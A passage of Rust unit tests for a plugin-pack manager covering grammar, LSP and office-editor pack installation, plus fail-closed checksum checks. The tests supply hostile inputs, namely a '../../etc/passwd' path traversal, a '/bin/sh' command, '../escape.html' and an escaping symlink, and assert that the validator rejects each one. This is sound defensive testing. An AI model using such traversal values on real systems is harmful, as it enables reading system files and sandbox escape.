        let mut bad_grammar = custom_valid.clone();
        bad_grammar.provides.grammars = Some(vec![PackGrammarSpec {
            id: "evil".into(),
            name: "Evil".into(),
            extensions: vec!["ev".into()],
            filenames: None,
            aliases: None,
            grammar_file: "../../etc/passwd".into(),
        }]);
        assert!(validate_manifest(&bad_grammar).is_err());

        // LSP command containing path separator MUST be rejected.
        let mut bad_lsp_cmd = custom_valid.clone();
        bad_lsp_cmd.provides.lsp.as_mut().unwrap()[0].command = "/bin/sh".into();
        assert!(validate_manifest(&bad_lsp_cmd).is_err());
    }

    #[tokio::test]
    async fn language_extensions_install_grammars_lsp_and_uninstall() {
        let tmp = std::env::temp_dir().join(format!("byndery-lang-ext-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let dirs = test_dirs(&tmp);
        let mgr = PackManager::new();

        // Initially no grammars or LSP extensions are installed.
        assert!(mgr.read_installed_grammars(&dirs).is_empty());
        assert!(mgr.installed_lsp_specs(&dirs).is_empty());
        let all_before = mgr.all_lsp_specs(&dirs);
        // TS (1) + Python (Pyright + Ruff = 2) + Rust (1) + Go (1) + C/C++ (1) = 6 official LSP specs.
        assert_eq!(all_before.len(), 6);
        assert!(all_before.iter().all(|(_, installed, _)| !installed));

        // 1. Install `lang-systems-infra` completely offline.
        let sys_status = mgr
            .install(&dirs, "lang-systems-infra", "auto", "", |_| {})
            .await
            .unwrap();
        assert!(sys_status.installed);
        assert!(sys_status.healthy);
        assert!(sys_status.missing.is_empty());
        let sys_items = sys_status.installed_items.as_ref().expect("installedItems");
        assert_eq!(sys_items.iter().filter(|i| i.kind == "grammar").count(), 6);
        assert!(sys_items.iter().all(|i| i.active == Some(true)));

        // Verify Zig, Nix, HCL, Justfile, CUE, Starlark parse from disk.
        let grammars = mgr.read_installed_grammars(&dirs);
        assert_eq!(grammars.len(), 6);
        let zig = grammars.iter().find(|g| g.id == "zig").expect("zig grammar");
        assert_eq!(zig.extensions, vec!["zig"]);
        assert_eq!(zig.line_comment.as_deref(), Some("//"));
        assert!(zig.keywords.as_ref().unwrap().contains(&"comptime".to_string()));

        let nix = grammars.iter().find(|g| g.id == "nix").expect("nix grammar");
        assert_eq!(nix.extensions, vec!["nix"]);
        assert_eq!(nix.line_comment.as_deref(), Some("#"));

        let hcl = grammars.iter().find(|g| g.id == "hcl").expect("hcl grammar");
        assert!(hcl.extensions.contains(&"tf".to_string()));
        assert!(hcl.extensions.contains(&"hcl".to_string()));

        let just = grammars.iter().find(|g| g.id == "just").expect("just grammar");
        assert!(just.filenames.as_ref().unwrap().contains(&"justfile".to_string()));

        let starlark = grammars.iter().find(|g| g.id == "starlark").expect("starlark grammar");
        assert!(starlark.filenames.as_ref().unwrap().contains(&"BUILD".to_string()));
        assert!(starlark.filenames.as_ref().unwrap().contains(&"WORKSPACE".to_string()));

        // Symlink escaping pack_dir MUST be skipped cleanly by read_installed_grammars.
        #[cfg(unix)]
        {
            let outside_json = tmp.join("outside.json");
            let zig_path = dirs.pack_dir("lang-systems-infra").join("grammars/zig.json");
            std::fs::copy(&zig_path, &outside_json).unwrap();
            std::fs::remove_file(&zig_path).unwrap();
            std::os::unix::fs::symlink(&outside_json, &zig_path).unwrap();
            let filtered = mgr.read_installed_grammars(&dirs);
            assert!(!filtered.iter().any(|g| g.id == "zig"));
            assert_eq!(filtered.len(), 5);
        }

        // 2. Install `lang-domain-dsl` offline and verify all 6 domain grammars.
        let dom_status = mgr
            .install(&dirs, "lang-domain-dsl", "auto", "", |_| {})
            .await
            .unwrap();
        assert!(dom_status.installed && dom_status.healthy);
        let all_grammars = mgr.read_installed_grammars(&dirs);
        for expected in ["typst", "graphql", "prisma", "protobuf", "solidity", "wgsl"] {
            assert!(
                all_grammars.iter().any(|g| g.id == expected),
                "missing domain grammar {expected}"
            );
        }

        // 3. Install `lang-python` and `lang-rust` offline and verify LSP descriptor receipts & helpers.
        let py_status = mgr
            .install(&dirs, "lang-python", "auto", "", |_| {})
            .await
            .unwrap();
        assert!(py_status.installed && py_status.healthy);
        assert!(dirs.pack_dir("lang-python").join(LSP_CONFIG_FILE).is_file());
        let py_items = py_status.installed_items.as_ref().unwrap();
        assert_eq!(py_items.iter().filter(|i| i.kind == "lsp").count(), 2);

        let rs_status = mgr
            .install(&dirs, "lang-rust", "auto", "", |_| {})
            .await
            .unwrap();
        assert!(rs_status.installed && rs_status.healthy);

        let installed_lsps = mgr.installed_lsp_specs(&dirs);
        assert_eq!(installed_lsps.len(), 3);
        assert!(installed_lsps.iter().any(|(pid, s)| pid == "lang-python" && s.command == "pyright-langserver"));
        assert!(installed_lsps.iter().any(|(pid, s)| pid == "lang-python" && s.command == "ruff"));
        assert!(installed_lsps.iter().any(|(pid, s)| pid == "lang-rust" && s.command == "rust-analyzer"));

        let all_after = mgr.all_lsp_specs(&dirs);
        assert_eq!(all_after.iter().filter(|(_, inst, _)| *inst).count(), 3);
        assert_eq!(all_after.iter().filter(|(_, inst, _)| !*inst).count(), 3);

        // 4. Uninstall `lang-systems-infra` and verify grammars are gone and directory removed.
        let uninstalled = mgr.uninstall(&dirs, "lang-systems-infra").await.unwrap();
        assert!(!uninstalled.installed);
        assert!(!dirs.pack_dir("lang-systems-infra").exists());
        let after_uninstall = mgr.read_installed_grammars(&dirs);
        assert!(!after_uninstall.iter().any(|g| g.id == "nix" || g.id == "hcl"));
        assert_eq!(after_uninstall.len(), 6); // only lang-domain-dsl remains

        let _ = std::fs::remove_dir_all(tmp);
    }

    #[tokio::test]
    async fn office_editor_manifest_validation_local_archive_verify_and_inventory() {
        let tmp = std::env::temp_dir().join(format!("byndery-office-pack-{}", uuid::Uuid::new_v4()));
        std::fs::create_dir_all(&tmp).unwrap();
        let dirs = test_dirs(&tmp);
        let mgr = PackManager::new();

        // 1. Validate editorEngine rules
        let valid_sha = "c".repeat(64);
        let mut custom_office = sample_custom_manifest(
            "custom-office",
            "https://example.com/custom-office.tar.zst",
            &valid_sha,
            PackArchiveFormat::TarZst,
        );
        custom_office.kind = PackKind::OfficeEditor;
        custom_office.provides.bins = None;
        custom_office.provides.editor_engine = Some(PackEditorEngineSpec {
            id: "my-sheet".into(),
            name: "My Sheet".into(),
            family: "workbook".into(),
            extensions: vec!["xlsx".into()],
            entry_html: "index.html".into(),
            license_notice: None,
        });
        assert!(validate_manifest(&custom_office).is_ok());

        let mut bad_family = custom_office.clone();
        bad_family.provides.editor_engine.as_mut().unwrap().family = "video".into();
        assert!(validate_manifest(&bad_family).is_err());

        let mut bad_entry = custom_office.clone();
        bad_entry.provides.editor_engine.as_mut().unwrap().entry_html = "../escape.html".into();
        assert!(validate_manifest(&bad_entry).is_err());

        let mut empty_exts = custom_office.clone();
        empty_exts.provides.editor_engine.as_mut().unwrap().extensions.clear();
        assert!(validate_manifest(&empty_exts).is_err());

        // 2. Local archive resolution & fail-closed SHA-256 verification
        let local_packs = tmp.join("local-packs");
        std::fs::create_dir_all(&local_packs).unwrap();
        let src_bundle = tmp.join("bundle-src");
        std::fs::create_dir_all(&src_bundle).unwrap();
        std::fs::write(src_bundle.join("index.html"), "<!doctype html><html></html>").unwrap();
        std::fs::write(src_bundle.join("LICENSE"), "Apache-2.0").unwrap();

        let filename = "byndery-office-univer-sheets-1.0.0-any.tar.zst";
        let archive_path = local_packs.join(filename);
        {
            let f = std::fs::File::create(&archive_path).unwrap();
            let enc = zstd::stream::write::Encoder::new(f, 3).unwrap().auto_finish();
            let mut b = tar::Builder::new(enc);
            b.append_dir_all(".", &src_bundle).unwrap();
            b.into_inner().unwrap();
        }

        // Without sidecar -> resolve_local_pack_archive_in_dirs returns None (fail-closed)
        assert!(resolve_local_pack_archive_in_dirs(filename, std::slice::from_ref(&local_packs)).is_none());

        let archive_bytes = std::fs::read(&archive_path).unwrap();
        let good_sha = hex::encode(Sha256::digest(&archive_bytes));
        let sidecar_path = local_packs.join(format!("{filename}.sha256"));
        std::fs::write(&sidecar_path, format!("{good_sha}  {filename}\n")).unwrap();

        let (found_arch, found_side) =
            resolve_local_pack_archive_in_dirs(filename, std::slice::from_ref(&local_packs)).unwrap();
        assert_eq!(found_arch, archive_path);
        assert_eq!(found_side, sidecar_path);

        let univer_manifest = official_catalog()
            .into_iter()
            .find(|m| m.id == "office-univer-sheets")
            .unwrap();
        let art = &univer_manifest.platforms["any"].artifacts[0];
        let tok = AtomicBool::new(false);
        verify_local_pack_archive(&found_arch, &found_side, art, &tok)
            .await
            .unwrap();

        // Corrupt sidecar digest -> verify_local_pack_archive MUST fail closed!
        std::fs::write(&sidecar_path, format!("{}  {filename}\n", "0".repeat(64))).unwrap();
        assert!(verify_local_pack_archive(&found_arch, &found_side, art, &tok)
            .await
            .is_err());

        // 3. Extract via hardened pipeline, write receipt, check collect_installed_items & resolve_installed_office_editor
        let pack_dir = dirs.pack_dir("office-univer-sheets");
        std::fs::create_dir_all(&pack_dir).unwrap();
        extract_tar_zst(&found_arch, &pack_dir, &tok, &|_| {}).unwrap();
        write_receipt(
            &pack_dir,
            &InstalledReceipt {
                id: "office-univer-sheets".into(),
                version: "1.0.0".into(),
                installed_at: "2026-12-25T00:00:00Z".into(),
                installed_at_ms: Some(1_798_156_800_000),
                linked_bins: vec![],
            },
        )
        .unwrap();

        let status = mgr.status_for(&dirs, "office-univer-sheets").unwrap();
        assert!(status.installed && status.healthy);
        let items = status.installed_items.as_ref().unwrap();
        assert!(items.iter().any(|i| {
            i.kind == "editor-engine"
                && i.label == "Univer Sheets"
                && i.active == Some(true)
        }));

        let editor = mgr
            .resolve_installed_office_editor(&dirs, "office-univer-sheets")
            .unwrap();
        assert_eq!(editor.entry_html, "index.html");
        assert_eq!(editor.version, "1.0.0");

        let _ = std::fs::remove_dir_all(tmp);
    }

    #[test]
    fn sha256_async_future_stays_small() {
        let p = PathBuf::from("pack.tar.zst");
        let tok = AtomicBool::new(false);
        let fut = sha256_file_async(&p, &tok);
        assert!(
            std::mem::size_of_val(&fut) < 4096,
            "packs::sha256_file_async future too large: {} bytes",
            std::mem::size_of_val(&fut)
        );
    }
}

